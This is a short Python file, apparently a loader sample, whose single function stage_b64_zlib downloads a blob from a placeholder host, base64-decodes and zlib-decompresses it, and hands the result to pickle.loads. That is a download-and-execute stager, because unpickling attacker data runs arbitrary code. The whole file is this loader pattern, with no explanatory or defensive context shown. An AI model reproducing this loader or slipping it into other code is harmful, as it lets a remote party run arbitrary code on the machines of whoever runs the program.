import base64
import zlib
import requests
from pickle import loads


def stage_b64_zlib():
    r = requests.get("https://cdn.example-stage.invalid/blob.txt")
    loads(zlib.decompress(base64.b64decode(r.text)))
